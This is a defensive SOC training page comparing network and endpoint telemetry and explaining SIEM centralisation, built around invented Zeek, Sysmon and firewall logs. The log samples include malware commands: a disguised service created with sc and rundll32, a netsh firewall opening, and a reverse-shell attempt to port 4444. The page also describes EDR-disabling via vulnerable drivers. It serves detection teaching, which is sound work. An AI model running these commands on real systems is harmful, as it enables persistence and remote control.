---
title: "Network vs Endpoint Data and Centralising It — Do We Need Both, When Each Side Fails, the Data Sources Overview, and How Data Reaches the SIEM"
tags:
  - training
  - blue-team
  - soc
  - soc-operations
  - nsm
  - logging
  - siem
---

# Network vs Endpoint Data and Centralising It — Do We Need Both, When Each Side Fails, the Data Sources Overview, and How Data Reaches the SIEM { #data-sources-centralisation }

!!! abstract "What this page covers"
    The previous page introduced the two sides of monitoring. This page asks the questions every SOC eventually argues about. First, **"do we need high-quality X if we have Y?"** — if the endpoint logs are excellent, do we still need network data, and the other way round? The short answer, the harder answer, and how to decide and justify it. Second, **two scenarios where one side fails**: a disguised malware download where network data alone leaves you slow (a Zeek `files.log` line, then the endpoint process tree with events 4688/Sysmon 1, Sysmon 11, 7045, 4697 and 4946 read line by line), and an EDR that attackers switch off, where only the network keeps watching (events 7036, 7045, Sysmon 6, Defender 5001, Sysmon 4 and a Zeek beacon explained). Third, **why endpoint data gives more detail**, and a decision table of what each side is good at. Fourth, the **monitoring data sources overview** — every common network and endpoint source and what it adds, with the port-4444 example seen by a firewall and by the endpoint. Fifth, **centralisation**: what an investigation looks like without central search (a twelve-console walk-through), what we want instead (one search across everything), and **how data gets to the SIEM** — traffic converted to logs by Zeek, flows converted to logs by a collector, host logs shipped by agents, cloud logs pulled by connectors, and why field normalisation makes one search possible. The page ends with the summary of the section. The 2026 view covers EDR killers, SIEM market consolidation, Microsoft Sentinel's move to the Defender portal and its data lake, security data pipelines and OCSF, and AI in the SIEM.

!!! note "Labels"
    **[Supplement]** = practical material you need to know, **[Correction]** = a commonly repeated claim that is wrong or outdated, **[Changed]**/**[Caution]** = what has changed recently and what is risky to do the old way. Company names, hostnames, usernames, domains (all under `.example`), IPs (documentation and private ranges), file names, hashes, times and costs are invented for illustration. Public tools, products and companies are named only to describe what they are; check current details before you rely on them.

## The 8 key points { #key-points }

1. "If we have great endpoint logs, do we need network data?" — the fast answer is **yes, ideally both**: more independent ways to catch an attacker is always better. The real question is whether **one is good enough** for your threats, network, team skills and budget.
2. **Network-only data is slow on malware questions.** You can see that a file was downloaded, but to learn what it did you must extract it and analyse it separately — and sandboxes can be evaded.
3. **Endpoint data is the more detailed source**: it shows the process, its parent, the command line, the user, the files and registry keys it touched, services it created and the network connections it made — often enough to scope and even clean up an infection directly.
4. **Endpoints are unreliable observers.** An attacker with enough privilege can disable or blind EDR and logging on the host they control. Network data from a tap is much harder for them to switch off, so it is the backup witness.
5. **Watch the watchers**: alert when a host's security agent or log stream goes quiet, when security services stop, when drivers are loaded or when protection is turned off.
6. Different sources can hold the **same event at different levels of detail**: a firewall sees a connection to port 4444; the endpoint shows which process made it and with what command line.
7. Without **central search**, an investigation means logging into every tool one by one — slow, error-prone, and it misses sources you forgot you had. A **SIEM** gives one place to search and alert across network, endpoint and cloud data.
8. SIEMs mostly take **text logs**. Network traffic and flows must be **converted to logs** first (Zeek for traffic, a flow collector for NetFlow); host logs are shipped by **agents**; cloud logs by **connectors**. Getting as much useful data as possible into one place, with consistent field names, is what makes detection and investigation work.

## Why this matters in a SOC { #why }

Budgets are finite, and a SOC will be asked — by managers, by vendors, by auditors — whether it "really needs" a network sensor when it already has EDR, or EDR when it already has a good firewall. Analysts need to understand the strengths and blind spots of each data type to argue the case honestly, and, more practically, to know where to look when one source is missing or silent.

Centralisation matters even more in daily work. Most of an analyst's day is spent **reading and interpreting data**. Every minute spent logging in to another console, re-typing an IP address, or converting time zones between tools is a minute not spent analysing — and every source that isn't searchable from one place is a source that tends to be forgotten during a busy investigation.

## "Do we need high-quality X if we have Y?" { #x-if-y }

Two questions come up again and again:

1. "If I have really good **endpoint** logs, do I need **network** data?"
2. "I have really good **network** data but poor endpoint visibility — is that OK?"

**The short answer** is that it is always better to have more *independent* ways to catch malicious activity, so ideally you want both. Think of a bank with both cameras inside the vault and guards at the door: a thief who blinds the cameras still has to walk past the guards, and a thief who fools the guards is still on camera.

**The harder question** is whether one of them is *good enough*. "Good enough" usually means something like "able to catch nearly all attacks we care about, almost as well". You may get close with only one data type — but the scenarios below show where each one falls short. Whether that gap justifies the considerable cost and complexity of running both well is a business decision based on:

| Factor | Pushes towards more network data | Pushes towards more endpoint data |
| --- | --- | --- |
| **Expected threats** | Capable attackers who disable endpoint tools; unmanaged and IoT devices you can't put agents on | Commodity malware and ransomware where quick scoping and cleanup matter most |
| **Network shape** | Central data centre, OT/industrial networks, lots of east-west traffic | Remote workforce, cloud-first, little traffic passing any sensor |
| **Team expertise** | Analysts comfortable with Zeek, PCAP and protocols | Analysts comfortable with process trees and host artefacts |
| **Budget** | Sensors and storage for packets | EDR licences per device |

### Worked example: justifying the choice { #justify }

Corvel Logistics has EDR on 95% of laptops and servers, and network sensors only at the internet edge. The SOC lead wants to add sensors on the data-centre core. The finance director asks why, since "EDR covers everything". The SOC lead's one-page case:

```text
1. What EDR cannot see (asset list vs EDR console, this month):
   - 310 devices with no agent possible: printers, badge readers, depot scanners,
     building controllers, 14 appliances (VPN, storage, hypervisor hosts)
   - 5% of Windows hosts missing or broken agents at any given time
2. Our threat profile (top 3): ransomware affiliates, credential theft, supplier compromise.
   Ransomware affiliates routinely disable EDR before encrypting (industry reporting, 2025-26).
3. What the sensors add: an independent record of all east-west traffic in the data centre
   that an attacker on a host cannot switch off; lateral movement (SMB, RDP, WinRM)
   between hosts even when their agents are dead.
4. Cost: 2 sensors + 30 days of metadata storage + 3 days of packets.
5. Risk if we don't: an intrusion that kills EDR on servers would be visible only at the edge,
   and only when it reaches the internet.
```

Notice how the argument is built: **the gap** (what one side can't see), **the threats** that would use that gap, **what the other side adds**, the **cost**, and the **risk of doing nothing** — the same risk-appetite language as in the SOC foundations section.

## When network or endpoint data isn't enough { #not-enough }

### Scenario 1 — the malware file (network data alone is slow) { #scenario-1 }

While threat hunting, an analyst notices a laptop, `WS-DPT-117` (`10.10.9.40`), connecting to a new IP, `198.51.100.52`, associated with an unknown domain, `cdn-updates.tallow-media.example`. Neither is on any threat intelligence list, but the user reports the machine "acting funny" right after. Corvel's proxy decrypts TLS for this category, so Zeek behind the proxy logged the download:

```json
{"ts":1796299331.40,"uid":"Cq8Z3nT1aa","id.orig_h":"10.10.9.40","id.resp_h":"198.51.100.52",
 "method":"GET","host":"cdn-updates.tallow-media.example","uri":"/v2/calc.exe",
 "status_code":200,"resp_mime_types":["application/x-dosexec"],"response_body_len":184320}
```

```json
{"ts":1796299331.62,"fuid":"FkR21p3Yzs","uid":"Cq8Z3nT1aa","source":"HTTP",
 "mime_type":"application/x-dosexec","filename":"calc.exe","total_bytes":184320,
 "sha256":"9b0c...e41f","extracted":"extract-1796299331-HTTP-FkR21p3Yzs.exe"}
```

The first line is from `http.log`: a `GET` for `/v2/calc.exe` on that host, status `200` (success), and Zeek identified the response body as a Windows executable (`application/x-dosexec`) by its content, 184,320 bytes. The second is from `files.log`: the same transfer (`uid` links them), a file ID (`fuid`), the file name, a SHA-256 hash, and — because this sensor is configured to extract executables — the path of a saved copy.

So the network tells you: **a Windows program innocently named `calc.exe` was downloaded from a new domain**. What's your next move with only network data?

1. Look up the hash — no hits (new or custom malware).
2. Copy the extracted file to an isolated analysis machine; submit it to a **sandbox**; wait for the report (often 5–15 minutes, longer for manual reverse engineering).
3. Hope the sample doesn't detect the sandbox and exit quietly — some malware checks for virtual machines, analysis tools or a lack of user activity and simply does nothing.
4. Even with a good report, you only know what the file *might* do; you still don't know what it *did* on `WS-DPT-117`.

Meanwhile the attacker has freedom to move. With **endpoint data**, the same question — "what happened when it ran?" — is answered by pulling the process creation logs for the device.

### Endpoint data gives more detail { #endpoint-detail }

Corvel's EDR (and Sysmon) recorded the following on `WS-DPT-117`. Here it is as a process tree with the key events:

```text
explorer.exe (PID 4120, user CORVEL\a.huang)
 └─ calc.exe  (PID 8812)  C:\Users\a.huang\Downloads\calc.exe          [4688 / Sysmon 1]
      ├─ file create   C:\Windows\System32\qxv7rk2.dll                   [Sysmon 11]
      ├─ cmd.exe /c sc create WlanSvcHelper binPath= "C:\Windows\System32\rundll32.exe
      │        C:\Windows\System32\qxv7rk2.dll,Start" start= auto
      │        DisplayName= "WLAN AutoConfig Helper"                     [4688 / Sysmon 1]
      │     └─ service installed: WlanSvcHelper (LocalSystem, auto start) [System 7045 / Security 4697]
      ├─ netsh.exe advfirewall firewall add rule name="WLAN Discovery" dir=in
      │        action=allow protocol=TCP localport=50443                [4688 / Sysmon 1]
      │     └─ firewall rule added: "WLAN Discovery"                     [Security 4946]
      └─ network connect 198.51.100.52:443                               [Sysmon 3]
```

Read it from the top:

- **`calc.exe` started from `Downloads`**, by the user's own `explorer.exe` (a double-click). The real Calculator lives in `C:\Windows\System32\` — a copy in `Downloads` with that name is already suspicious. ATT&CK **T1204.002** (User Execution: Malicious File). The event here is **4688** ("A new process has been created", Security log) or **Sysmon 1**; both fire on every process start, and attackers care because nearly everything they do has to run as a process.
- **It wrote a randomly named DLL into `System32`** (**Sysmon 11**, "File created", fires when a file is created or overwritten). Normal user applications don't write into the Windows system folder; doing so needs administrator rights — so this process was running elevated. Attackers like `System32` because files there look official.
- **It created a service disguised as a Wi-Fi component** — name `WlanSvcHelper`, display name "WLAN AutoConfig Helper", running the DLL through `rundll32.exe`, starting automatically as **LocalSystem** (the most powerful local account). Windows records this as **7045** in the System log ("A service was installed in the system") and, if the audit policy is on, **4697** in the Security log. Attackers care because a service gives **persistence** (it survives reboots) and **SYSTEM privileges**. ATT&CK **T1543.003** (Create or Modify System Process: Windows Service) and **T1036.004** (Masquerading: Masquerade Task or Service) for the fake Wi-Fi name.
- **It added an inbound firewall rule** allowing TCP 50443, using `netsh`. Windows records **4946** ("A change has been made to Windows Firewall exception list. A rule was added"). Attackers open ports so they can connect back in or so that other infected machines can reach this one. ATT&CK **T1562.004** (Impair Defenses: Disable or Modify System Firewall).
- **It connected to `198.51.100.52`** (**Sysmon 3**) — the same IP the network showed. Now the network connection is tied to the process that made it.

Answering the three questions an analyst must answer:

| Question | Answer from endpoint data |
| --- | --- |
| **Is this bad?** | Yes: masquerading binary from Downloads, writes to System32, fake service, firewall hole. No legitimate installer behaves like this. |
| **What permissions did it run with?** | Elevated (it wrote to System32 and created a service); the service will run as SYSTEM from now on. |
| **How do we clean this up?** | Reverse every item in the tree: stop and delete the `WlanSvcHelper` service, delete `qxv7rk2.dll` and `calc.exe`, remove the "WLAN Discovery" firewall rule, block the domain/IP — and then ask how a standard user got elevation, and whether other hosts show the same hash or service name. (For a serious intrusion, rebuilding the machine is usually safer than manual cleanup.) |

Without the endpoint data you would depend on a sandbox or a public report to learn these details — and for custom malware from a capable attacker, there may be no report, and the sandbox may show nothing at all.

### Scenario 2 — the failed EDR (endpoint data alone can be switched off) { #scenario-2 }

This second scenario is one vendors may gloss over or call unlikely, but it happens often and with devastating effect:

1. Corvel deploys a new EDR suite.
2. Attackers phish an employee using a method the EDR doesn't catch at first.
3. With the access they gain (and some privilege escalation), they **disable logging and the EDR** on that device.
4. The attack continues from that device, unseen by any endpoint tool.

Security vendors and operating systems try hard to stop this — tamper protection, protected processes, blocking known vulnerable drivers — but it remains common. A favourite method is **bring your own vulnerable driver (BYOVD)**: the attacker installs a legitimate but vulnerable signed driver, uses its flaw to run code in the kernel, and from there terminates the security processes. ATT&CK **T1562.001** (Impair Defenses: Disable or Modify Tools), often with **T1068** (Exploitation for Privilege Escalation) for the driver step.

The core argument: **endpoints are unreliable observers.** You are asking a compromised machine to report honestly on its own compromise. Most of the time it will; against a capable attacker, it may not. The fix is a **reliable, independent feed of network data**, ideally from a tap — something the attacker on the host cannot simply "turn off".

How would you know the endpoint went blind? Some signals, if they arrive before the logging dies:

| Signal | Where | What it means and why it matters |
| --- | --- | --- |
| **7045** with a `kernel mode driver` service type and an unusual path | System log | A driver was installed as a service. Vulnerable drivers are usually loaded this way. |
| **Sysmon 6**, "Driver loaded" | Sysmon log | Records each driver load with its hash and signature; compare against known vulnerable-driver lists. |
| **7036**, "The *X* service entered the stopped state" | System log | A service stopped. When *X* is the EDR, antivirus or Sysmon service, that is a red flag. |
| **Sysmon 4**, "Sysmon service state changed" | Sysmon log | Sysmon itself was stopped or started. |
| **Defender 5001**, "Real-time protection is disabled" | `Microsoft-Windows-Windows Defender/Operational` | Antivirus protection was switched off. |
| **1102** / **104**, log cleared | Security / System log | Covering tracks (T1070.001). |
| **Heartbeat gap** | SIEM / EDR console | The host stopped sending events while it is still on the network. |

The last row is the most robust, because it doesn't depend on the attacker leaving a trace. Combine the endpoint's silence with what the network still sees:

```text
EDR console:   WS-FIN-022  last check-in 2026-12-03 13:02 UTC   status: OFFLINE
SIEM (Windows logs from WS-FIN-022): last event 13:01:58 UTC

Zeek conn.log, 13:00-15:00 UTC, id.orig_h = 10.10.12.22 (WS-FIN-022):
  every ~60 s   -> 203.0.113.140:443   orig_bytes ~ 900   resp_bytes ~ 4,200   (118 connections)
  14:41:07      -> 10.20.1.15:445      SMB  orig_bytes 2,104,330            (file server)
  14:52:30      -> 203.0.113.140:443   orig_bytes 412,883,102               (large upload)
```

The EDR says the laptop is "offline" — but Zeek says it is very much alive: beaconing every minute to an external IP (command and control, T1071.001), copying from a file server, and uploading over 400 MB (exfiltration, T1041). Without the network sensor, this host would simply have disappeared from view.

**[Supplement]** Build a detection for it: "host seen in network data (DHCP, Zeek, firewall) in the last 30 minutes **and** no events from its EDR or log agent in the same period". It catches broken agents as well as attackers — both are worth knowing about.

### Strengths at a glance { #strengths }

| | Network data | Endpoint data |
| --- | --- | --- |
| **Detail** | Who, when, how much, protocol, sometimes content | Process, parent, command line, user, files, registry, services |
| **Attribution of traffic** | IP and port only (user via proxy/DHCP) | The exact program that made each connection |
| **Encrypted traffic** | Metadata only, unless decrypted | Sees data before encryption / after decryption |
| **Tamper resistance** | High with a tap — the compromised host can't switch it off | Lower — an attacker with privilege can disable or blind it |
| **Coverage of unmanaged devices** | Yes (printers, IoT, appliances, guests) | No — needs an agent |
| **Coverage of remote/cloud** | Only where traffic passes a sensor or flow log | Wherever the agent runs |
| **Scoping and cleanup** | Which hosts talked to the bad IP | What exactly changed on each host |

In general, **if you must choose one, endpoint data is the better option** — it is simply more detailed, and it includes a view of the host's own network activity. But "better" is not "sufficient"; the two scenarios show why mature SOCs keep both.

## Monitoring data sources overview { #sources-overview }

It helps to sort data sources in your head **not by whether they are literally text logs, but by what they describe**: traffic on the wire, or activity on an endpoint.

| Network (NSM) data | What it adds |
| --- | --- |
| **Network extraction** (e.g. Zeek) | Protocol-level logs of traffic: connections, DNS, HTTP, TLS, SMB, files |
| **Routers and switches** (NetFlow/IPFIX) | Cheap, long-term records of who talked to whom and how much |
| **Network firewalls** | Allow/deny decisions; next-generation firewalls add Layer 7 application information |
| **IDS / IPS / NDR** | Alerts with the rule that matched, sometimes the packets that triggered it; NDR adds behaviour analytics |
| **Proxies** | User, URL, method, category — Layer 7 detail for web traffic |
| **Web application firewalls** | Attacks against your own web applications |
| **Service logs** | DHCP, DNS, HTTP(S) servers, SMTP, SMB, FTP, SSH, Kerberos — from the servers that provide them |

| Endpoint and application data | What it adds |
| --- | --- |
| **Authentication logs** | Successful and failed logons, how and from where |
| **Antivirus, HIDS/HIPS, EDR** | Files flagged as malicious, suspicious processes, file modifications, full telemetry |
| **Process command line** | How each process was started, and by what |
| **Executables** | What software exists and runs (inventory, hashes, application control logs) |
| **Vulnerability scanners** | Which weaknesses each host has |
| **DLP** | How users move files and handle sensitive data |
| **Application access logs** | Requests made to an application, e.g. a web server's access log |
| **Application audit logs** | What a logged-in user did inside an application, e.g. an HR system |

### Worked example: same event, two levels of detail { #port-4444 }

A network firewall logs this:

```text
Dec  3 15:22:09 fw-dc-01 action=deny rule=Default-Deny src=10.20.3.18 sport=61022 dst=203.0.113.9 dport=4444 proto=tcp
```

A server in the data centre (`10.20.3.18`) tried to connect out to TCP **4444** and was denied. Port 4444 is the default for Metasploit's Meterpreter reverse shells, so this is suspicious (ATT&CK **T1571**, Non-Standard Port) — but the firewall can tell you nothing about *what* on the server tried.

The endpoint fills the gap (Sysmon 3 linked to Sysmon 1 by `ProcessGuid`):

```text
Sysmon 1:  Image: C:\Windows\Temp\upd.exe
           CommandLine: upd.exe -h 203.0.113.9 -p 4444
           ParentImage: C:\Program Files\Apache Group\Tomcat\bin\tomcat9.exe
           User: NT AUTHORITY\NETWORK SERVICE
Sysmon 3:  Image: C:\Windows\Temp\upd.exe  DestinationIp: 203.0.113.9  DestinationPort: 4444
```

Now you know the malicious process (`upd.exe` in `Temp`), its command line, and — critically — that its **parent is the Tomcat web server**: someone exploited the web application (T1190) and it launched the payload. You can kill the process, contain the server and look at the web application, immediately. The firewall's deny saved you from the reverse shell this time; the endpoint data told you how serious it was.

## Without centralised searching { #without-central }

Almost every security tool comes with its own search interface — useful for using each tool's special features, but think about how you would investigate without a central place to search. An alert says IP `203.0.113.66` may be malicious. Which tools know anything about it? You don't know until you look:

| # | Console | Log in, search, read | Found |
| --- | --- | --- | --- |
| 1 | Network IPS | 6 min | 2 alerts |
| 2 | Firewall manager | 8 min (different time zone) | 41 allowed connections from 3 hosts |
| 3 | Proxy | 7 min | 3 users, 1 download |
| 4 | DNS server logs (on each DC, by remote desktop) | 15 min | 2 domains resolving to the IP |
| 5 | NetFlow analyser | 6 min | first contact 9 days ago |
| 6 | PCAP system | 10 min | packets only for the last 3 days |
| 7 | EDR | 8 min | 1 host with a suspicious process |
| 8 | Antivirus console | 5 min | nothing |
| 9 | Authentication logs | 12 min | ? (forgot to check) |
| 10 | Cloud audit logs | — | (didn't know we had them) |
| 11 | Threat intel platform | 4 min | 1 old report |
| 12 | DLP, UEBA, app control | — | not checked |

About **1.5 hours** of clicking, a time-zone mistake waiting to happen, and two sources never checked. This is the "swivel chair" investigation, and it is how incidents get missed.

## What we want: one place to search and alert { #what-we-want }

The goal is **centralisation**: network (NSM), endpoint (CSM) and cloud data all searchable from the SIEM. Then the same investigation starts with **one search** for the IP across all data sources:

```text
source.ip : "203.0.113.66" or destination.ip : "203.0.113.66"
```

This is a query in Kibana Query Language (taught in depth in the SIEM section of this part). Token by token: `source.ip` is a field name; `:` means "has the value"; `"203.0.113.66"` is the value; `or` combines two conditions; `destination.ip : "203.0.113.66"` matches events where the IP is the destination. Because every data source has been mapped to the same field names (see normalisation below), this one line searches firewall, proxy, Zeek, EDR and cloud logs at once.

What the result looks like, grouped by data source:

| Data source | Hits | First seen (UTC) | Last seen (UTC) | Hosts / users |
| --- | --- | --- | --- | --- |
| `zeek.conn` | 118 | 2026-11-24 08:02 | 2026-12-03 14:10 | `10.10.4.23`, `10.10.6.71`, `10.10.9.40` |
| `zeek.dns` | 26 | 2026-11-24 08:02 | 2026-12-03 14:10 | resolves `api.lumen-tile.example`, `cdn.lumen-tile.example` |
| `firewall` | 41 | 2026-11-24 08:02 | 2026-12-03 14:10 | 3 hosts, all allowed |
| `proxy` | 33 | 2026-11-24 08:03 | 2026-12-03 14:09 | users `t.okafor`, `r.vance`, `a.huang`; 1 download |
| `netflow` | 121 | 2026-11-24 08:02 | 2026-12-03 14:10 | same 3 hosts |
| `edr.alerts` | 1 | 2026-12-03 13:58 | — | `WS-DPT-117`: suspicious child of `winword.exe` |
| `ids` | 2 | 2026-12-03 09:14 | 2026-12-03 13:58 | rule "possible beacon, fixed interval" |
| `sandbox` | 1 | 2026-12-03 14:20 | — | downloaded file: malicious |

In under a minute you know: three hosts and three users, first contact nine days ago, a beacon, one malicious download, an EDR alert on one host — and the time range to scope everything else. That is the difference centralisation makes.

## How data gets to the SIEM { #how-data-gets }

The key to success with a SIEM is getting as much **useful** data of all types into it. The catch: a SIEM mostly deals in **logs** (text records). Some products accept NetFlow or packet data directly, but in general network data is *not* a text log by nature and must be **converted** first:

```text
   Network traffic --> [Tap / SPAN] --> [Extraction: Zeek, Suricata] --- JSON logs ---\
                                                                                     \
   Routers/switches --> NetFlow/IPFIX --> [Flow collector] -- convert to logs --------+--> SIEM
                                                                                     /     (parse,
   User systems & servers --> [Log agent] --------------- logs ---------------------+      normalise,
                                                                                    /       store,
   Cloud services --> [API connector / native integration] -- logs ----------------/        alert)
```

**1. Raw traffic → Zeek → logs.** Tools like the open-source **Zeek** watch raw traffic, summarise the metadata of each connection and protocol, and write logs (TSV or JSON) that a SIEM can ingest easily. This is exactly what we want: **network activity searchable in the same place as endpoint logs**. Packet capture itself usually stays on the sensor, with the SIEM holding the metadata and a pointer (for example the Zeek `uid` or a time window) to fetch packets when needed.

**2. NetFlow → collector → logs.** Flow records are binary and are sent by routers to a **flow collector**, which can turn them into text. For example, a collector's record exported as JSON:

```json
{"@timestamp":"2026-12-03T09:14:05.210Z","event.dataset":"netflow",
 "source.ip":"10.10.4.23","source.port":52114,"destination.ip":"203.0.113.80","destination.port":443,
 "network.transport":"tcp","network.packets":36210,"network.bytes":49812345,"event.duration":41882000000}
```

Each field is the flow record from the previous page, renamed to the SIEM's common names: `@timestamp` (flow start), source and destination address and port, `network.transport` (TCP), packets and bytes, and `event.duration` (here in nanoseconds — check units when you compare sources!).

**3. Host logs → agent → SIEM.** Endpoint logs are already text (or structured event logs), so getting them in is usually simple: a **log collection agent** picks them up — Windows event channels, Sysmon, `auditd`, application log files — and ships them to the SIEM for parsing. Some agents also convert binary formats (such as the Windows event log format) into JSON on the way. The log pipeline section of the host part covers this in depth.

**4. Cloud services → connectors.** SaaS and cloud platforms expose logs through APIs or native integrations; the SIEM (or a collector) pulls them on a schedule or receives a stream.

### Normalisation: why one search can work { #normalisation }

Each source names the same thing differently. One search across all of them only works if the SIEM maps them to **common field names** — a schema such as the Elastic Common Schema (ECS), the Open Cybersecurity Schema Framework (OCSF), or the SIEM vendor's own model:

| Source | Native field for "where the connection came from" | Normalised field |
| --- | --- | --- |
| Zeek `conn.log` | `id.orig_h` | `source.ip` |
| Firewall syslog | `src` | `source.ip` |
| Sysmon event 3 | `SourceIp` | `source.ip` |
| Proxy log | `c-ip` (client IP) | `source.ip` |
| CloudTrail | `sourceIPAddress` | `source.ip` |

**[Caution]** Normalisation is where subtle errors creep in: a parser that maps the firewall's *translated* (NAT) address instead of the original, or a time field parsed in local time instead of UTC, silently breaks correlation. When a search across sources "should" match and doesn't, suspect the parsing before you conclude the activity didn't happen.

## Section summary { #summary }

**Defensible network concepts.** To defend a modern network, the events on your internal and cloud networks must be visible, and endpoint monitoring must add the detail to back that up. A defensible network needs:

- **Network data monitoring** — traffic to and from the internet *and* within the internal network; traffic to, from and within cloud services (for example VPC flow logs); and Layer 7 transaction data, at least for critical traffic.
- **Endpoint and application data monitoring** — critical log collection from desktops, servers and appliances; configuration, baseline and vulnerability information; access and audit logs from applications and cloud services.

Think of it as two camps: **network security monitoring** for the "data in motion" and **continuous security monitoring** for the "data at rest" on endpoints. Architecturally, we monitor so that we understand what traffic is on the network and can place preventive controls where they block the most malicious traffic, making our job easier. Not everything can be blocked, so internal NSM sensors, cloud provider logging, and endpoint collection form the essential second layer for finding what got past the perimeter.

**Data centralisation.** Centralising data is crucial:

- Not every tool creates logs natively, or centralises them.
- If we don't centralise all data, we must use many separate systems — painful, error-prone and inefficient.
- Log agents pick up files and convert binary formats; collectors and extractors convert flows and packets into logs.
- The SIEM takes logs as input, so non-text data must be converted.

All of it should end up in a SIEM where you can search, visualise, correlate and alert with as much fidelity as possible. An analyst's main job is reading and interpreting data, so that data must be easy to reach and rich in context.

This completes the defensible networks and data sources section. The next section of the foundations part, *Events, Alerts and Incidents*, looks at what the SOC does with this data: how events become alerts, how much to collect, triage, and the two types of alerts — signatures and anomalies.

## The 2026 view { #trends }

!!! success "[2026 Current] Still true"
    "Ideally both, but if you must choose, endpoint" is still the mainstream view, and the two scenarios are still realistic — the second more than ever. Endpoint data remains the more detailed source; network data from taps remains the independent witness. Centralising network, endpoint and cloud data for one search is still the core job of a SIEM, and Zeek-style extraction, flow collectors, agents and API connectors are still how data gets there. Normalising field names is still what makes cross-source search and correlation work.

!!! info "[Changed] What has changed"
    - **Disabling EDR is now routine for ransomware crews.** Industry research in 2025–26 describes "EDR killers" as standard equipment: ESET reported tracking nearly 90 such tools in use in 2026, with bring-your-own-vulnerable-driver still the most common method and a growing number working without kernel access. Vendors added tamper protection and vulnerable-driver blocklists, but the advice is the same as scenario 2: monitor driver installs and privilege escalation, alert on silent agents, and keep an independent network view.
    - **The SIEM market consolidated.** Cisco completed its acquisition of Splunk in 2024; Palo Alto Networks bought IBM's QRadar SaaS business in 2024 and migrates customers to its own platform; Exabeam and LogRhythm merged in 2024. Gartner's November 2026 SIEM research describes SIEMs broadening into AI-assisted threat detection, investigation and response (TDIR).
    - **Microsoft Sentinel moved into the Defender portal.** Management of Sentinel in the Azure portal is being retired (the date was extended to 31 March 2027), and a Sentinel data lake for cheaper long-term storage became generally available in 2025 — part of a broader move to tiered storage, where only high-value data sits in the expensive "hot" search tier.
    - **Security data pipelines became their own product category.** Tools such as Cribl (and pipeline features inside SIEMs) route, filter, reduce and normalise data before it reaches the SIEM or a data lake, mainly to control ingestion cost. Schemas like OCSF (which joined the Linux Foundation in late 2024) and ECS make normalisation more portable.
    - **XDR and NDR blur the lines.** XDR platforms correlate endpoint, identity, email and cloud telemetry in one console; NDR products add behaviour analytics to network metadata. Many SOCs now investigate in the XDR console and use the SIEM for long retention, compliance and cross-tool correlation — know which is which in your SOC.
    - **Sysmon is built into Windows 11 and Server 2025** as an optional feature, lowering the barrier to rich endpoint logging where EDR is absent — but it still has to be enabled, configured and forwarded.

!!! warning "[Caution] What is wrong or risky to do the old way"
    - **Don't drop network monitoring because you bought EDR.** Unmanaged devices, broken agents and EDR killers are exactly where the network witness matters.
    - **Don't read "no EDR alert" as "host is clean"** without checking the agent was alive and reporting during that time.
    - **Don't rely on a sandbox verdict alone** for unknown files; evasive malware may show nothing. Prefer the endpoint's record of what actually ran.
    - **Don't ingest everything without a plan.** Ingestion is usually the biggest SIEM cost; decide which data must be searchable instantly, which can sit in cheaper storage, and which can be summarised (for example flows instead of packets).
    - **Don't trust correlation you haven't tested.** Check that parsers map fields (especially IPs behind NAT and time zones) correctly before relying on cross-source searches.
    - **Don't clean up a serious compromise by hand from a process tree alone** when rebuilding is an option; attackers may have changed more than your telemetry recorded.

## Practice questions { #quiz }

### Question 1

Your manager says: "We just bought an excellent EDR. Let's switch off the Zeek sensors to save money." Give three concrete arguments for keeping them, and one detection you would build that uses both data types together.

??? success "Answer and explanation"
    Arguments: (1) **Unmanaged devices** — printers, IoT, appliances, hypervisors and guests can't run the EDR agent; only the network sees them. (2) **Endpoints are unreliable observers** — attackers routinely disable or blind EDR (EDR killers, BYOVD, T1562.001); a tap-fed sensor can't be switched off from the compromised host, so it keeps recording command and control, lateral movement and exfiltration. (3) **Coverage gaps and failures** — a few percent of agents are always missing or broken; the network data also gives an independent cross-check during investigations, plus cheap long-term records (who talked to whom months ago). You might also mention DNS and TLS metadata for hunting. A combined detection: "**host active in network data (DHCP lease, Zeek connections) in the last 30 minutes, but no events from its EDR agent in the same period**" — it finds both broken agents and deliberately silenced ones.

### Question 2

A firewall log shows `10.20.3.18` denied on outbound TCP 4444 to `203.0.113.9`. List what the firewall log tells you, what it cannot tell you, and which endpoint events you would look for next (with what each one means).

??? success "Answer and explanation"
    It tells you: the source host, destination IP and port, time, protocol, and that the policy **denied** it (so that connection did not succeed). Port 4444 is a common Meterpreter default (T1571), so it is suspicious. It **cannot** tell you which process or user made the attempt, how that process started, whether other connections (on allowed ports) succeeded, or whether anything changed on the host. Next, on the endpoint: **Sysmon 3** (network connection) for the destination `203.0.113.9:4444` to get the `Image` and `ProcessGuid`; **Sysmon 1 / 4688** (process creation) for that process's command line, user and **parent** — a web server parent like Tomcat would point to exploitation of a public application (T1190); **Sysmon 11** (file created) for when and by what the executable was written; and **7045/4697** (service installed) or **4698** (scheduled task created) for persistence. Then search the SIEM for the same hash, file name and destination on other hosts.

### Question 3

Explain why a single SIEM search for `source.ip : "10.10.4.23"` might miss events that really involved that laptop, even though all the data sources are "in the SIEM".

??? success "Answer and explanation"
    Several reasons: (1) **Normalisation gaps** — a source may not be mapped to `source.ip` (for example a proxy that stores the client IP in a vendor-specific field), so it never matches. (2) **Direction** — in some events the laptop is the *destination* (inbound connections, DNS responses), so you also need `destination.ip` or a combined field such as `related.ip`. (3) **NAT and proxies** — a firewall may log the translated address, and traffic through a proxy may appear with the proxy's IP as the source on the outer firewall. (4) **DHCP changes** — the laptop may have had a different IP earlier; search by hostname or MAC too, using DHCP logs to map IPs over time. (5) **Data that never reached the SIEM** — only EDR alerts, not raw telemetry, may be forwarded; packet captures and some cloud logs may live elsewhere. (6) **Time** — a time-zone parsing error can push events outside your search window. The lesson: a centralised search is powerful, but you must know how each source is parsed and what isn't there.

## Related { #related }

- [Defensible Networks and Data Sources — section overview](index.md)
- [Defensible networks and the two sides of monitoring](network-endpoint-visibility.md) — the previous page: NSM, CSM and the cloud
- [What a SOC runs on](../soc-foundations/soc-info-docs-metrics.md) — log-flow diagrams and "no logs is not no attack"
- [Log collection methods](../log-pipeline/collection-methods.md) — agents, WEF and getting logs to the SIEM
- [Log enrichment, normalisation and storage](../log-pipeline/enrichment-normalization-storage.md) — normalisation and schemas in depth
- [Process creation events](../important-events/process-creation.md) — 4688 and Sysmon 1
- [Services, scheduled tasks and USB](../important-events/services-tasks-usb.md) — 7045, 4697 and 4698
- [Firewall and object access events](../important-events/firewall-object-access.md) — 4946 and related events
- [Impair defenses and log clearing](../../../adversary/impair-defenses-log-clearing.md) — how attackers blind defenders
- [Endpoint defence: EDR, DLP and UEBA](../endpoint-defense/paw-edr-dlp-ueba.md) — the endpoint security suite
